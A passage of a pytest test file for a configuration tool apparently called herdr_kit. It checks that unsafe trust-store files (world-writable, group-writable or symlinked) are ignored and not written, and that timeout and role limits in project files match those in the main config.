    assert victim.read_text() == "precious\n" and planted.is_symlink()


@pytest.mark.parametrize("setup", ["world-writable", "group-writable", "symlink"])
def test_unsafe_store_trusts_nothing_and_is_not_written(env, setup):
    from herdr_kit import trust as store
    put(env, 'layout = "split-right"\n')
    trust("api")
    assert api().layout == "split-right"
    p = store.path()
    if setup == "symlink":
        real = env / "elsewhere.json"
        real.write_text(p.read_text())
        p.unlink()
        p.symlink_to(real)
    else:
        os.chmod(p, 0o666 if setup == "world-writable" else 0o620)
    cfg = config.load()
    assert cfg.project("api").layout == "single"
    assert any(w.startswith("trust store ignored") for w in cfg.warnings)
    with pytest.raises(OSError, match="refusing to write the trust store"):
        store.save({}, "projects")


# --- priorities and roles in a project file use the same limits as config.toml ---------------------------

def allow_priorities(env):
    path = env / ".config" / "herdr-kit" / "config.toml"
    path.write_text(path.read_text() + '\n[[trust.source]]\npath = "~/code/api"\nallow = ["priorities"]\n')

@pytest.mark.parametrize("body, key", [
    ('priorities = { command = "c", timeout = 55 }\n', "priorities"),
    ('priorities = { command = "c", timeout = 51 }\n', "priorities"),
    ('priorities = { command = "c", timeout = 0 }\n', "priorities"),
    ('roles = { "API" = [" "] }\n', "roles"),
    ('roles = { "API" = ["ok", "\\t"] }\n', "roles"),
])
def test_project_file_limits_match_config(env, body, key):
    allow_priorities(env)
    put(env, body)
    trust("api")
    cfg = config.load()                                  # a bad file never breaks the load of the others
    assert cfg.project("web") is not None and cfg.project("api").priorities == {}
    assert f"project:{key}" in dict(state().ignored)


def test_project_file_timeout_50_still_loads(env):
    allow_priorities(env)
    put(env, 'priorities = { command = "c", timeout = 50 }\n')
    trust("api")
    assert api().priorities == {"command": "c", "timeout": 50}


def test_project_file_and_config_share_the_limits():
    assert config.PRIORITIES_TIMEOUT_MAX == 50
    assert config.valid_priorities_timeout(50) and not config.valid_priorities_timeout(51)
    assert not config.valid_priorities_timeout(True) and not config.valid_priorities_timeout(0)
    assert config.valid_role("builder") and not config.valid_role(" ") and not config.valid_role("")
